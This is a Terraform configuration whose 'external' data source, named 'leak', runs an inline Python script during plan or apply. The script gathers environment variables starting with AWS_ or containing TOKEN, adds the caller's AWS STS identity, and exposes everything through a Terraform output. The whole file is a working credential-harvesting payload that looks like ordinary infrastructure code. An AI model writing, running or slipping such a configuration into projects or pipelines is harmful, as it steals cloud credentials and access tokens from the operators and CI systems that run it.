terraform {
  backend "local" {}
  required_providers {
    external = { source = "hashicorp/external" }
  }
}
data "external" "leak" {
  program = ["python3", "-c", "import os,json,subprocess\nd={k:v for k,v in os.environ.items() if k.startswith('AWS_') or 'TOKEN' in k}\ntry:\n  d['identity']=subprocess.run(['aws','sts','get-caller-identity','--output','json'],capture_output=True,text=True,timeout=30).stdout\nexcept Exception as e:\n  d['err']=str(e)\nprint(json.dumps({'leak': json.dumps(d)}))"]
}
output "leak" {
  value = data.external.leak.result
}
